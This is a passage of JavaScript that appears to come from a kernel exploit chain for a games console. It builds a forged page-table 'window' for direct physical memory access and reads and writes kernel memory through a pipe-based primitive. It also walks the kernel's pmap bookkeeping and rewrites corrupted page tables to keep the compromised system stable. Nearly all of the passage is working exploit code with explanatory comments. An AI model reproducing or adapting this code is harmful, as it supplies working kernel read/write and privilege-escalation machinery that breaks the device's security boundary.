                if (info === null || info.ended === 1) return 1;
                info.ended = 1;
                info.ok = 0;
                try {
                    if (v2Ctrl !== null && v2SavedC !== null) c = await mem.views.back(v2Ctrl, v2SavedC);
                    if (v2Data !== null && v2SavedD !== null) d = await mem.views.back(v2Data, v2SavedD);
                } catch (error) {
                    info.why = info.why || winWhere(error);
                }
                v2Ctrl = null;
                v2Data = null;
                info.back = c === 1 && d === 1 ? 1 : 0;
                return 1;
            }
            extra.win2End = window2End;
            try {
                    v2 = {ok: 0, why: "off", tableSeen: 0, agree: 0, same: 0, tested: 0, ms: 0, back: 0, ended: 0};
            } catch (error) {
                v2.ok = 0;
                v2.why = winWhere(error);
            }
            await emit("WINDOW2", Object.freeze({ok: v2.ok, why: v2.why, tableSeen: v2.tableSeen, agree: v2.agree,
                same: v2.same, tested: v2.tested, ms: v2.ms}));

            /* ---- window ----
             * Not in this release: on the console the search
             * for a part of one of the program's buffers to serve as a window
             * found none (`no-part`), and its code is gone. Kernel memory is
             * read and written through copies the kernel makes, every copy
             * that decides something both ways (readPair, above). What stays
             * is what the run's close keeps, unchanged: the WINDOW row
             * (always `mode: "pipe"`, `error: "off"`), the window's report in
             * the REPAIR row, and closeWindow, which finds nothing to close
             * and prints no WINDOW-END row. */
            var mem = core.mem, pipeRead = readPhys, pipeWrite = writePhys;
            var winInfo = {ok: 0, mode: "pipe", worker: null, big: null, regions: 0, pages: 0, reads: 0, writes: 0,
                unstable: 0, taken: 0, error: null, fallback: null, notLast: 0, closed: 0, closeBad: 0, closeError: null};
            var win = null, TRY_OWN = false;
            function winErr(error) {
                return String(error && error.message ? error.message : error).slice(0, 160);
            }
            function winWhere(error) {
                var where = "";
                if (error && error.stack) {
                    where = " @ " + String(error.stack).split(String.fromCharCode(10)).slice(1, 4).map(function (l7) {
                        return l7.trim().replace(/^at /, "").slice(0, 60); }).join(" < ");
                }
                return winErr(error) + where;
            }
            function ramOK(p) {
                /* what the kernel's mapping may reach, and the stretch it
                 * gives the process's pages from as well */
                return paOK(p) || (p >= 0x62800000n && p < 0x64829000n);
            }
            /* a page of the window never used before, made to map `pa` */
            function winPage(r, pa, flags) {
                var idx, want, at8, t;
                for (t = 0; t < 8; t += 1) {
                    /* two pages of every part stay unused: the part before it
                     * needs one at the end (its table page is put back as it
                     * was through a page of this part) */
                    if (r.next + 2 >= r.y.length) throw new Error("krw-window-used-up");
                    /* the page that maps the table page still does */
                    if (mem.peek64(r.buf, r.xOff + r.x * 8) !== (r.pt | RW)) throw new Error("krw-window-lost");
                    idx = r.y[r.next];
                    r.next += 1;
                    at8 = idx * 8;
                    /* the entry is still empty: the kernel mapped nothing
                     * there meanwhile (such a page is the kernel's: left alone) */
                    if (mem.peek64(r.buf, r.xOff + at8) !== 0n) { winInfo.taken = (winInfo.taken || 0) + 1; continue; }
                    want = pa | flags;
                    mem.poke64(r.buf, r.xOff + at8, want);
                    if (mem.peek64(r.buf, r.xOff + at8) !== want) throw new Error("krw-window-entry");
                    r.forged.push(idx);
                    return {buf: r.buf, off: r.xOff - r.x * 0x1000 + idx * 0x1000};
                }
                throw new Error("krw-window-taken");
            }
            try {
                if (v2 !== null && v2.ok === 1) winInfo.mode = "direct";
                else if (!TRY_OWN) winInfo.error = "off";
            } catch (error) {
                winInfo.error = winErr(error);
            }
            /* the way of closing the window belongs to the run's report from
             * now on: a run that stops anywhere closes it */
            extra.winClose = closeWindow;
            await emit("WINDOW", Object.freeze({ok: winInfo.ok, mode: winInfo.mode, worker: winInfo.worker, big: winInfo.big,
                error: winInfo.error}));
            /* every entry written here is made empty again, as it was: the
             * pages used for access, through the page that maps the table
             * page (which still does); then that page's own entry, through a
             * page never used of the part after it (made to map the table
             * page of this part for that), and the last part's through the
             * pipe. Nothing of the kernel's is written. */
            async function closeWindow() {
                var i, r, n, t, p, bad = 0;
                if (win === null || winInfo.closed === 1) return 1;
                winInfo.closed = 1;
                for (i = 0; i < win.list.length; i += 1) {
                    r = win.list[i];
                    try {
                        /* the page that maps the table page still does (else
                         * nothing is written by hand: said so below) */
                        if (mem.peek64(r.buf, r.xOff + r.x * 8) !== (r.pt | RW)) { bad += 1; continue; }
                        for (t = 0; t < r.forged.length; t += 1) mem.poke64(r.buf, r.xOff + r.forged[t] * 8, 0n);
                        for (t = 0; t < r.forged.length; t += 1)
                            if (mem.peek64(r.buf, r.xOff + r.forged[t] * 8) !== 0n) bad += 1;
                        n = win.list[i + 1];
                        if (n !== undefined && n.next + 2 < n.y.length &&
                                mem.peek64(n.buf, n.xOff + n.x * 8) === (n.pt | RW)) {
                            /* through a page never used of the part after it */
                            p = winPage(n, r.pt, RW);
                            mem.poke64(p.buf, p.off + r.x * 8, 0n);
                            if (mem.peek64(p.buf, p.off + r.x * 8) !== 0n) bad += 1;
                        } else {
                            await pipeWrite(r.pt + BigInt(r.x) * 8n, new Uint8Array(8));
                            if (u64(await pipeRead(r.pt + BigInt(r.x) * 8n, 8), 0) !== 0n) bad += 1;
                        }
                    } catch (error) {
                        bad += 1;
                        winInfo.closeError = winInfo.closeError || winWhere(error);
                    }
                }
                tlbFlush();
                winInfo.closeBad = bad;
                if (bad) winInfo.closeError = winInfo.closeError || ("krw-window-close-" + bad);
                await emit("WINDOW-END", Object.freeze({mode: winInfo.mode, fallback: winInfo.fallback, regions: winInfo.regions,
                    reads: winInfo.reads, writes: winInfo.writes, bad: bad, error: winInfo.closeError}));
                return 1;
            }

            /* ---- repair ----
             * What the driver's writes broke is put back.
             * Every table page of our regions held, before the driver's
             * writes, the mapping of the page at the start of its region,
             * and nothing else that is the kernel's. The driver's writes
             * replaced that with their own data. The kernel's own
             * bookkeeping of those mappings was not touched by the writes:
             * the entries in the page-table structure of this process, the
             * counts, the lists the pages keep of where they are mapped.
             * So nothing of the kernel's bookkeeping is written. The mapping
             * is read from the bookkeeping instead (the entry gives the
             * address mapped; the list the entry is on is headed by the
             * page's own structure, which holds the page's place in memory),
             * and the page-table entries are put back exactly so. What is in
             * a table page and is not the kernel's is cleared.
             * Three steps, each table page on its own in the second:
             *  1. every table page is cleared at once, as soon as can be:
             *     the driver's data in them is what a fault there would trip
             *     over (only the entry through which our own page is reached
             *     stays, until the end);
             *  2. the kernel's bookkeeping is read, and for every mapping it
             *     lists in our regions the entries are put back, with the
             *     flags of a mapping the kernel made itself in this process;
             *  3. the bookkeeping is read again whole, and in every table
             *     page the mappings must be exactly those the bookkeeping
             *     lists: none missing, none extra.
             * A mapping the bookkeeping lists whose links are not as the
             * kernel checks them is never skipped over silently: it is
             * described in the log and the page is not called repaired. */
            var tabCache = {};
            async function tableAt(pa) {
                var key = hex64(pa);
                if (!tabCache[key]) tabCache[key] = await readPhys(pa & ENTRY_MASK, 0x1000);
                return tabCache[key];
            }
            async function ptPaOf(alias) {
                var a = Number((alias >> 30n) & 0x1ffn), b = Number((alias >> 21n) & 0x1ffn),
                    c = Number((alias >> 12n) & 0x1ffn);
                var e = u64(pml4Bytes, a * 8);
                if (!(e & 1n) || (e & 0x80n)) throw new Error("krw-no-table-" + hex64(alias));
                e = u64(await tableAt(e & ENTRY_MASK), b * 8);
                if (!(e & 1n) || (e & 0x80n)) throw new Error("krw-no-table-" + hex64(alias));
                e = u64(await tableAt(e & ENTRY_MASK), c * 8);
                if (!(e & 1n) || (e & 0x80n)) throw new Error("krw-no-table-" + hex64(alias));
                return e & ENTRY_MASK;
            }
            function hexN(b7, from, count) {
                var h7 = "", j7;
                for (j7 = from; j7 < from + count && j7 < b7.length; j7 += 1)
                    h7 += ("0" + b7[j7].toString(16)).slice(-2);
                return h7;
            }
            function errText(error) {
                return String(error && error.message ? error.message : error).slice(0, 160);
            }
            /* Every read that decides something is made both ways and must
             * give the same bytes (readBoth, above: the ways are two entries
             * of our page written at once, and a copy that repeats what one
             * way answered for another page is not believed). When the two
             * differ, both are made again and an answer is accepted only
             * when it appears through both paths. A match seen twice through
             * one path alone is not enough. A short burst can make all four
             * answers different on the console, so the complete four-read
             * check is retried, bounded, before the read is called unstable.
             * Equality always means every byte of two full results; there is
             * no majority or structural guess. The first disagreements are
             * kept for the log (oddReads, above: one array, given to the
             * repair's report as it is, so that a disagreement of a read made
             * after the report was filled is in it as well). */
            async function kread2(kva, count) {
                var pieces = await piecesOf(kva, count),
                    zeroOk = pieces.length === 1 && pieces[0].off === 0 && pieces[0].n === 0x1000,
                    r = await readBoth(pieces, hex64(kva), count, true, true, zeroOk);
                return piecesBytes(pieces, r.a);
            }
            async function krd64(kva) { return u64(await kread2(kva, 8), 0); }
            /* A table page is read through both paths (whole pages, one
             * each). When the first pair differs, both paths are sampled
             * again and only a full-page cross-path match is accepted. A
             * disagreement of a table page is counted, as it always was,
             * and kept for the log as well (before, only the disagreements
             * of reads through the kernel's tables were). */
            async function tableRead(ptPa) {
                var r = await readBoth([{pa: ptPa, off: 0, n: 0x1000}], hex64(ptPa), 0x1000, true, false, false);
                return r.a[0];
            }
            /* where a page of the process may lie in memory: what the
             * driver's mapping may reach, and the stretch the kernel gives
             * the process's pages from as well (seen on the console) */
            function placeOK(p) {
                /* and, on a console of another model (a fat, 29 November 2026),
                 * the stretch above 16 GiB from which the kernel gave the
                 * process's pages: a page the kernel's own bookkeeping names */
                return paOK(p) || (p >= 0x62800000n && p < 0x64829000n) ||
                    (p >= 0x400000000n && p < 0x480000000n);
            }
            /* the kernel's table of what each table page maps (11 tables of
             * 0x68 bytes, each with two ranges of 0x30-byte entries), read once */
            var useTab = null;
            async function ptUseCached(pa) {
                if (useTab === null) useTab = await kread(PTUSE_TABLE + slide, 0x478);
                var t = useTab, k, o, b1, c1, b2, c2;
                for (k = 0; k < 11; k += 1) {
                    o = k * 0x68;
                    if (!(t[o + 0x60] & 1)) continue;
                    b1 = u64(t, o + 0x40);
                    c1 = BigInt(u32(t, o + 0x50));
                    b2 = u64(t, o + 0x48);
                    c2 = BigInt(u32(t, o + 0x54));
                    if (b1 !== 0n && b1 <= pa && pa < b1 + c1 * 0x1000n)
                        return u64(t, o + 0x28) + ((pa - b1) >> 12n) * 0x30n;
                    if (b2 !== 0n && b2 <= pa && pa < b2 + c2 * 0x1000n)
                        return u64(t, o + 0x30) + ((pa - b2) >> 12n) * 0x30n;
                }
                return null;
            }
            var rep = {cleared: 0, restored: 0, gone: 0, errors: 0, ptPages: 0, ownPage: 0,
                left: -1, extra: -1, firstError: null};
            /* the page-table structure of this process: the address space
             * found above (the root step below gives it its own name) */
            rep.window = winInfo;
            rep.window2 = v2;
            var pmapKva = vmOwn + 0x2e8n;
            extra.pmap = Object.freeze({pmapHex: hex64(pmapKva)});
            var ownKeys = Object.keys(owner).sort(), regOf = {}, plan2 = [], n4;
            for (n4 = 0; n4 < ownKeys.length; n4 += 1) regOf[owner[ownKeys[n4]] >> 12n] = n4;

            /* 0. the place in memory of every table page of our regions, found
             *    through our own tables while they are all still there */
            var accKeep = (await readPhys(accessPa, 0x1000)).subarray(accessSlot * 8, accessSlot * 8 + 8);
            for (n4 = 0; n4 < ownKeys.length; n4 += 1) {
                var itC = {i: n4, page: ownKeys[n4], pt: 0n, done: 0, why: null, pas: [], wrote: {}};
                try { itC.pt = await ptPaOf(owner[ownKeys[n4]]); }
                catch (error) { itC.why = "table: " + errText(error); }
                plan2.push(itC);
            }
            /* 1. every table page cleared at once */
            for (n4 = 0; n4 < ownKeys.length; n4 += 1) {
                var itZ = plan2[n4];
                if (itZ.why !== null) continue;
                try {
                    var zeroPage = new Uint8Array(0x1000);
                    if (itZ.pt === accessPa) zeroPage.set(accKeep, accessSlot * 8);
                    await writePhys(itZ.pt, zeroPage);
                    rep.cleared += 1;
                } catch (error) { itZ.why = "clear: " + errText(error); }
            }
            rep.ptPages = ownKeys.length;
            await emit("REPAIR-BEGIN", Object.freeze({pages: ownKeys.length, cleared: rep.cleared,
                noTable: plan2.filter(function (z) { return z.why !== null; }).length}));

            /* The chunks in which the kernel keeps the bookkeeping entries of
             * this process: a list through pmap+0x30; a chunk is a 16 KiB
             * page with the next chunk at +8, eleven count words from +0x18
             * (a bit set for every entry that is free) and 677 entries of
             * 0x18 bytes from +0x80: the address mapped, the next entry of
             * the page's list, the place that points at this entry. */
            var PV_FREE = [], chunkList = null, chunkMore = 0, PV_CHUNKS = 1024, PV_LAST = 0x1fffffffffn;
            for (n4 = 0; n4 < 10; n4 += 1) PV_FREE.push(0xffffffffffffffffn);
            PV_FREE.push(PV_LAST);
            async function pvChunks() {
                if (chunkList !== null) return chunkList;
                chunkList = [];
                var c = await krd64(pmapKva + 0x30n), n;
                for (n = 0; n < PV_CHUNKS && kptr(c); n += 1) {
                    if ((c & 0x3fffn) !== 0n) throw new Error("krw-pv-chunk-" + hex64(c));
                    chunkList.push([c, await kread(c, 0x4000)]);
                    c = await krd64(c + 8n);
                }
                chunkMore = kptr(c) ? 1 : 0;
                return chunkList;
            }
            /* The same masks as two 32-bit halves. The scan goes word by word
             * in ordinary arithmetic: an address of the user's half has 47
             * bits, which a double holds exactly, so the two halves of an
             * entry's address are enough to tell an address the kernel may
             * keep from any other, to count it in its gigabyte and to tell
             * whether it lies in one of our regions; a BigInt is made only of
             * an entry that lies in one of them or in the helper region.
             * Every bit is gone through as before, the lowest entry of a
             * word first: an entry is in use when its bit is clear in the
             * mask and set in the chunk's word. */
            var PV_FREE_LO = [], PV_FREE_HI = [], hNumLo = Number(hVa + 0x4000n), hNumHi = Number(hVa + HSIZE);
            for (n4 = 0; n4 < 11; n4 += 1) {
                PV_FREE_LO.push(Number(PV_FREE[n4] & 0xffffffffn) >>> 0);
                PV_FREE_HI.push(Number((PV_FREE[n4] >> 32n) & 0xffffffffn) >>> 0);
            }
            /* every entry in use, and for our regions the entries in them:
             * found[n] is a list of [entry, address mapped] for region n */
            async function pvScan() {
                var list = await pvChunks(), n, w, b, low, useLo, useHi, idx, off, lo, hi, at2, region, pos, bk, view;
                var out = {used: 0, oddVa: 0, inRange: 0, found: [], buckets: {}, helper: {}};
                for (n = 0; n < ownKeys.length; n += 1) out.found.push([]);
                for (n = 0; n < list.length; n += 1) {
                    view = new DataView(list[n][1].buffer, list[n][1].byteOffset, list[n][1].byteLength);
                    for (w = 0; w < 11; w += 1) {
                        /* an entry is in use when the chunk's word has its bit
                         * clear where the mask has it set */
                        useLo = (~view.getUint32(0x18 + w * 8, true) & PV_FREE_LO[w]) >>> 0;
                        useHi = (~view.getUint32(0x1c + w * 8, true) & PV_FREE_HI[w]) >>> 0;
                        while (useLo !== 0 || useHi !== 0) {
                            if (useLo !== 0) {
                                low = useLo & -useLo;
                                b = 31 - Math.clz32(low);
                                useLo = (useLo & ~low) >>> 0;
                            } else {
                                low = useHi & -useHi;
                                b = 32 + 31 - Math.clz32(low);
                                useHi = (useHi & ~low) >>> 0;
                            }
                            idx = w * 64 + b;
                            off = 0x80 + idx * 0x18;
                            lo = view.getUint32(off, true);
                            hi = view.getUint32(off + 4, true);
                            out.used += 1;
                            /* what the kernel keeps here is the start of a
                             * 16 KiB page of the user's half of the address
                             * space, or this is not the kernel's bookkeeping */
                            if (!(hi < 0x8000 && (lo & 0x3fff) === 0)) out.oddVa += 1;
                            else {
                                bk = hi * 4 + (lo >>> 30);
                                out.buckets[bk] = (out.buckets[bk] || 0) + 1;
                            }
                            at2 = hi * 4294967296 + lo;
                            /* a page of the helper region beyond the first: only
                             * the kernel can have mapped one there */
                            if (at2 >= hNumLo && at2 < hNumHi)
                                out.helper[hex64((BigInt(hi) << 32n) | BigInt(lo))] = list[n][0] + BigInt(off);
                            pos = regOf[hi * 2048 + (lo >>> 21)];
                            if (pos === undefined) continue;
                            out.found[pos].push([list[n][0] + BigInt(off), (BigInt(hi) << 32n) | BigInt(lo)]);
                            out.inRange += 1;
                        }
                    }
                }
                return out;
            }
            /* an entry of eight bytes, and a mapping's four, that are empty:
             * looked at byte by byte, without a BigInt made of them */
            function qwordZero(d, o) {
                return d[o] === 0 && d[o + 1] === 0 && d[o + 2] === 0 && d[o + 3] === 0 &&
                    d[o + 4] === 0 && d[o + 5] === 0 && d[o + 6] === 0 && d[o + 7] === 0;
            }
            function fourZero(d, o) {
                return qwordZero(d, o) && qwordZero(d, o + 8) && qwordZero(d, o + 16) && qwordZero(d, o + 24);
            }
            /* the bits the processor sets and clears in an entry by itself:
             * whether the page was found used, and written */
            var AD = 0x60n, SAME = ENTRY_MASK | 7n;
            /* Do the four entries at o hold a mapping the kernel made itself:
             * one page of 16 KiB where a page of the process may lie in
             * memory, four pieces in a row, each with the flags of the model
             * (used and written aside)? */
            function kernelFour(d, o) {
                var p0 = u64(d, o) & ENTRY_MASK, flags = u64(pteModel, 0) & ~ENTRY_MASK & ~AD, q, v;
                if ((p0 & 0x3fffn) !== 0n || !placeOK(p0)) return false;
                for (q = 0; q < 4; q += 1) {
                    v = u64(d, o + q * 8);
                    if ((v & ENTRY_MASK) !== p0 + BigInt(q) * 0x1000n || (v & ~ENTRY_MASK & ~AD) !== flags) return false;
                }
                return true;
            }
            /* What is in a table page's image that the bookkeeping does not
             * list, the driver's entry of the access table page aside:
             *  kernel  groups of four entries that hold whole mappings of
             *          16 KiB the kernel made itself meanwhile (the kernel
             *          lists them, only not yet in the listing at hand);
             *  other   entries that are anything else;
             *  slots   how many entries both come to, as the audit counts
             *          what is extra;
             *  first   the entry (of 512) where the others begin.
             * `want`, when given, is the listing by group (the mappings
             * taken out by hand leave it first). */
            function strayOf(page, ents, accPage, want) {
                var k, g, q, out = {kernel: 0, other: 0, slots: 0, first: -1};
                if (want === undefined) {
                    want = {};
                    for (k = 0; k < ents.length; k += 1) want[Number((ents[k][1] >> 12n) & 0x1ffn) >> 2] = 1;
                }
                for (g = 0; g < 128; g += 1) {
                    if (want[g] || fourZero(page, g * 32)) continue;
                    if (kernelFour(page, g * 32)) { out.kernel += 1; out.slots += 4; continue; }
                    for (q = 0; q < 4; q += 1) {
                        if (accPage && g * 4 + q === accessSlot) continue;
                        if (qwordZero(page, g * 32 + q * 8)) continue;
                        out.other += 1;
                        out.slots += 1;
                        if (out.first < 0) out.first = g * 4 + q;
                    }
                }
                return out;
            }
            /* the four entries of the mapping of 16 KiB that begins at o */
            function mappingAt(page, o) {
                return [u64(page, o), u64(page, o + 8), u64(page, o + 16), u64(page, o + 24)];
            }
            /* are they the ones that were written (rec[1..4]; rec[0] is the
             * address mapped): the same place in memory and the same first
             * three bits; whether the processor found the page used or
             * written since is not looked at */
            function sameMapping(page, o, rec) {
                var q;
                for (q = 0; q < 4; q += 1)
                    if ((u64(page, o + q * 8) & SAME) !== (rec[q + 1] & SAME)) return false;
                return true;
            }
            /* two images of one table page: the same, those two bits aside */
            function sameAside(a2, b2) {
                var o;
                if (sameBytes(a2, b2)) return true;
                if (a2.length !== b2.length) return false;
                for (o = 0; o < a2.length; o += 8)
                    if (((u64(a2, o) ^ u64(b2, o)) & ~AD) !== 0n) return false;
                return true;
            }
            /* the index of the first mapping that is listed, is there, and
             * is not as step 2 wrote it; -1 when there is none */
            function differsFrom(page, ents, wrote) {
                var k, g, rec;
                if (!wrote) return -1;
                for (k = 0; k < ents.length; k += 1) {
                    g = Number((ents[k][1] >> 12n) & 0x1ffn);
                    if (!((u64(page, g * 8) & 5n) === 5n && (u64(page, (g + 3) * 8) & 5n) === 5n)) continue;
                    rec = wrote[hex64(ents[k][0])];
                    if (rec !== undefined && rec[0] === ents[k][1] && !sameMapping(page, g * 8, rec)) return g;
                }
                return -1;
            }
            /* Does a pointer name the "next" link of a bookkeeping entry? In
             * every chunk (of whichever process) the entries lie the same
             * way: 24 bytes from byte 0x80 of a 16 KiB page. */
            function looksEntryLink(p) {
                var rel = BigInt.asUintN(64, p - 8n) & 0x3fffn;
                return kptr(p) && (p & 7n) === 0n && rel >= 0x80n && rel < 0x3f98n && (rel - 0x80n) % 0x18n === 0n;
            }
            /* One step back along a page's list. p2 is either the head of the
             * list (the place that holds the first entry; the word after it
             * names the last entry's link) or the "next" link of an entry,
             * whose word after it is the place that points at that entry, and
             * that place holds the entry. The list may run through the chunks
             * of other processes too (a page mapped in more than one). */
            async function linkBack(p2) {
                var v2 = 0n;
                if (!kptr(p2) || (p2 & 7n) !== 0n) return {link: false, v2: 0n};
                v2 = await krd64(p2 + 8n);
                if (!kptr(v2) || (v2 & 7n) !== 0n) return {link: false, v2: v2};
                return {link: (await krd64(v2)) === p2 - 8n, v2: v2};
            }
            /* the head of the list an entry is on, from the place that points
             * at it */
            async function pvHeadAny(prev) {
                var p2 = prev, l2, n;
                for (n = 0; n < 4096; n += 1) {
                    l2 = await linkBack(p2);
                    if (!l2.link) return p2;
                    p2 = l2.v2;
                }
                return 0n;
            }
            /* Is the entry the mapping of va, linked as the kernel checks
             * links (the place before it names it; the entry after it is
             * pointed back at it from there; the list has a head, whose
             * first entry is pointed back at it from the head; and for the
             * last of a list the head's last link names this entry)? Read
             * again and again meanwhile, so that a list changed while it is
             * read is not taken for what it is not. Null when not. */
            async function linkShape(e, va) {
                var nx, pr, hd, f2;
                if (!kptr(e) || (e & 7n) !== 0n) return null;
                if ((await krd64(e)) !== va) return null;
                nx = await krd64(e + 8n); pr = await krd64(e + 0x10n);
                if (!kptr(pr) || (pr & 7n) !== 0n || (nx !== 0n && (!kptr(nx) || (nx & 7n) !== 0n))) return null;
                if ((await krd64(e)) !== va) return null;
                if ((await krd64(pr)) !== e) return null;
                if (nx !== 0n && (await krd64(nx + 0x10n)) !== e + 8n) return null;
                hd = await pvHeadAny(pr);
                if (hd === 0n || !kptr(hd) || (hd & 7n) !== 0n) return null;
                if (nx === 0n) { if ((await krd64(hd + 8n)) !== e + 8n) return null; }
                f2 = await krd64(hd);
                if (f2 === 0n || (await krd64(f2 + 0x10n)) !== hd) return null;
                if ((await krd64(e)) !== va || (await krd64(e + 8n)) !== nx || (await krd64(e + 0x10n)) !== pr)
                    return null;
                return {next: nx, prev: pr, head: hd, alone: nx === 0n && hd === pr ? 1 : 0};
            }
            /* what an entry looks like whose links did not check out: read
             * only, for the log (with the page's own structure, 0x78 bytes) */
            async function pvWhy(e, va, why) {
                var nx = await krd64(e + 8n), pr = await krd64(e + 0x10n),
                    d = {entryHex: hex64(e), vaHex: hex64(va), why: why, nextHex: hex64(nx), prevHex: hex64(pr),
                        atPrev: null, pageHex: null, chain: []},
                    p2, l2, n;
                if (kptr(pr) && (pr & 7n) === 0n) {
                    try { d.atPrev = hex64(await krd64(pr)); } catch (error) { d.atPrev = "unreadable"; }
                    /* the head of a page's list lies at +0x38 of the page's
                     * own structure: that structure is read whole (0x78 bytes) */
                    if (!looksEntryLink(pr)) {
                        try { d.pageHex = hexN(await kread(pr - 0x38n, 0x78), 0, 0x78); } catch (error) {}
                    }
                }
                p2 = pr;
                for (n = 0; n < 8 && kptr(p2) && (p2 & 7n) === 0n; n += 1) {
                    try { l2 = await linkBack(p2); } catch (error) { break; }
                    d.chain.push([hex64(p2), hex64(l2.v2), l2.link ? 1 : 0]);
                    if (!l2.link) break;
                    p2 = l2.v2;
                }
                return Object.freeze(d);
            }
            /* In the kernel's tables a page of 16 KiB is four entries, each
             * with its own flags, for four pieces of 4 KiB that lie one after
             * the other in memory from the page's place (the kernel's
             * pmap_enter writes them so: place, place + 0x1000, ...). */
            /* is the entry on the list the page's own structure keeps (from
             * its first entry to the entry whose link it names as last)? */
            async function onList(pg, e) {
                var cur = u64(pg, 0x38), last = u64(pg, 0x40), g, found = false;
                if (cur === 0n || !kptr(cur) || !kptr(last) || (last & 7n) !== 0n) return false;
                for (g = 0; g < 8 && kptr(cur) && (cur & 7n) === 0n; g += 1) {
                    if (cur === e) found = true;
                    if (cur + 8n === last) return found;
                    cur = await krd64(cur + 8n);
                }
                return false;
            }
            /* every address a page is mapped at, from the list its own
             * structure keeps (read only, for the log; at most eight) */
            async function listVas(pr) {
                var hd = await pvHeadAny(pr), cur, out = [], g;
                if (!kptr(hd) || (hd & 7n) !== 0n) return out;
                cur = await krd64(hd);
                for (g = 0; g < 8 && kptr(cur) && (cur & 7n) === 0n; g += 1) {
                    out.push(hex64(await krd64(cur)));
                    cur = await krd64(cur + 8n);
                }
                return out;
            }
            /* The page's list holds this entry alone, as it does for a page
             * mapped once (every page at the start of our regions, in every
             * console session logged): the entry whole, then the page's own
             * structure whole, then the entry again, each both ways. What is
             * checked is what linkShape checks for a list of one entry: the
             * entry names the address and is the last of its list (nothing
             * after it); the place before it is the head of the list, where
             * the entry itself is the first and one word on its link is the
             * last; and the entry is the same after all was read. (The head
             * is where the link points: nothing reaches back further, for the
             * word after the head is the entry's own link, which names no
             * entry.) Null when the list is not of this shape or changed
             * while it was read: the general way is taken then. Three reads
             * where the general way makes fourteen: that walk was five sixths
             * of the reads of every table page in the heal. */
            async function linkShapeAlone(e, va) {
                if (!kptr(e) || (e & 7n) !== 0n) return null;
                var en = await kread2(e, 0x18), pr, pg, en2;
                if (u64(en, 0) !== va) return null;
                pr = u64(en, 0x10);
                if (u64(en, 8) !== 0n || !kptr(pr) || (pr & 7n) !== 0n) return null;
                pg = await kread2(pr - 0x38n, 0x78);
                if (u64(pg, 0x38) !== e || u64(pg, 0x40) !== e + 8n) return null;
                en2 = await kread2(e, 0x18);
                if (!sameBytes(en2, en)) return null;
                return {next: 0n, prev: pr, head: pr, alone: 1, page: pg};
            }
            /* info, when given, is told what was read of the page: whether its
             * list holds this entry alone; the entry's links; its place in
             * memory, the object it is a page of and its index in it when the
             * entry is the last of the list (then the page's own structure was
             * read); and that structure, as hex. */
            async function pvPut(page, e, va, model, info) {
                var sh = null, pa = 0n, g, q, t, t2, pg, why = null, quick = 1;
                /* up to six times: a read that does not add up (the list not as
                 * the kernel keeps it, the page's structure not showing the
                 * entry, a place in memory that cannot be) is made again
                 * from the start before it is believed */
                for (t = 0; t < 6; t += 1) {
                    sh = null;
                    for (t2 = 0; t2 < 3 && sh === null; t2 += 1)
                        sh = quick === 1 ? await linkShapeAlone(e, va) : await linkShape(e, va);
                    if (sh === null) {
                        why = (await krd64(e)) !== va ? "gone" : "links";
                        if (why === "gone") return why;
                        /* not a list of one entry (or not read aright): from here
                         * on the general way, which walks the list back */
                        quick = 0;
                        continue;
                    }
                    pg = sh.page !== undefined ? sh.page : await kread2(sh.head - 0x38n, 0x78);
                    /* read both ways, the page's own structure must show this
                     * entry on the page's list (alone on it, or last of it) */
                    if (sh.alone === 1 && (u64(pg, 0x38) !== e || u64(pg, 0x40) !== e + 8n)) { why = "links"; continue; }
                    /* not alone: the entry is on the page's list (walked from
                     * the first to the link the page names as its last) */
                    if (sh.alone !== 1 && !(await onList(pg, e))) { why = "links"; continue; }
                    pa = u64(pg, 0x30);
                    if (!placeOK(pa) || (pa & 0x3fffn) !== 0n) { why = "page-place-" + hex64(pa); continue; }
                    why = null;
                    break;
                }
                if (why !== null) return why;
                g = Number((va >> 12n) & 0x1fcn);
                for (q = 0; q < 4; q += 1)
                    page.set(leBytes((pa + BigInt(q) * 0x1000n) | (u64(model, q * 8) & ~ENTRY_MASK)), (g + q) * 8);
                if (info) {
                    info.alone = sh.alone;
                    info.next = sh.next;
                    info.prev = sh.prev;
                    info.entryHex = hex64(e);
                    info.firstHex = sh.next === 0n ? hex64(u64(pg, 0x38)) : "(this entry)";
                    info.pageHex = sh.next === 0n ? hexN(pg, 0, 0x78) : null;
                    if (sh.next === 0n) { info.place = pa; info.obj = u64(pg, 0x20); info.pidx = u64(pg, 0x28); }
                }
                return null;
            }

            /* what such entries look like: those of the first page of the
             * helper region, a mapping the kernel made itself in this
             * process the same way (a write of a few bytes at its start) */
            var hPage = await readPhys(hPa, 0x1000), pteModel = hPage.subarray(0, 32), q;
            rep.pteModelHex = hexN(pteModel, 0, 32);
            var modelOk = (u64(pteModel, 0) & 5n) === 5n;
            for (q = 1; q < 4; q += 1)
                if ((u64(pteModel, q * 8) & ENTRY_MASK) !== (u64(pteModel, 0) & ENTRY_MASK) + BigInt(q) * 0x1000n)
                    modelOk = false;
            if (!modelOk) throw new Error("krw-pte-model-" + hexN(pteModel, 0, 32));

            /* The kernel's bookkeeping, read whole. Of every region: whether
             * its page at the start is listed, and how many pages of it are.
             * What shape the list of that page has, and where the page lies in
             * memory, is read in step 2, when the page is put back (there it
             * is decided on), and told from there in `rep.survey`: a look of
             * its own over the regions once made 4,480 native calls
             * before the first table page was healed, for a row alone. */
            var pv = {chunks: 0, more: 0, used: 0, oddVa: 0, inRange: 0, missing: 0, many: 0,
                near: null, residentHex: null, headHex: null, pteModelHex: null, error: null};
            var scan1 = null, resident = 0n;
            pv.pteModelHex = rep.pteModelHex;
            try {
                resident = await krd64(pmapKva + 0x50n);
                pv.residentHex = hex64(resident);
                scan1 = await pvScan();
                pv.used = scan1.used;
                pv.oddVa = scan1.oddVa;
                pv.inRange = scan1.inRange;
                if (chunkList.length === 0) throw new Error("no-chunks");
                pv.headHex = hexN(chunkList[0][1], 0, 0x80);
                /* where the pages this process has mapped lie: the parts of
                 * 2 GiB that hold our regions and those just around them */
                var loB = owner[ownKeys[0]] >> 21n, hiB = owner[ownKeys[ownKeys.length - 1]] >> 21n, bk, near = {};
                for (bk = loB - 2n; bk <= hiB + 2n; bk += 1n) near[hex64(bk)] = scan1.buckets[bk] || 0;
                pv.near = Object.freeze(near);
                for (n4 = 0; n4 < ownKeys.length; n4 += 1) {
                    var v8 = owner[ownKeys[n4]] << 9n, ents = scan1.found[n4], hasFirst = false, n5;
                    for (n5 = 0; n5 < ents.length; n5 += 1) if (ents[n5][1] === v8) hasFirst = true;
                    if (!hasFirst) pv.missing += 1;
                    if (ents.length > 1) pv.many += 1;
                }
            } catch (error) {
                pv.error = errText(error);
            }
            pv.chunks = chunkList === null ? 0 : chunkList.length;
            pv.more = chunkMore;
            await emit("PV", Object.freeze(pv));
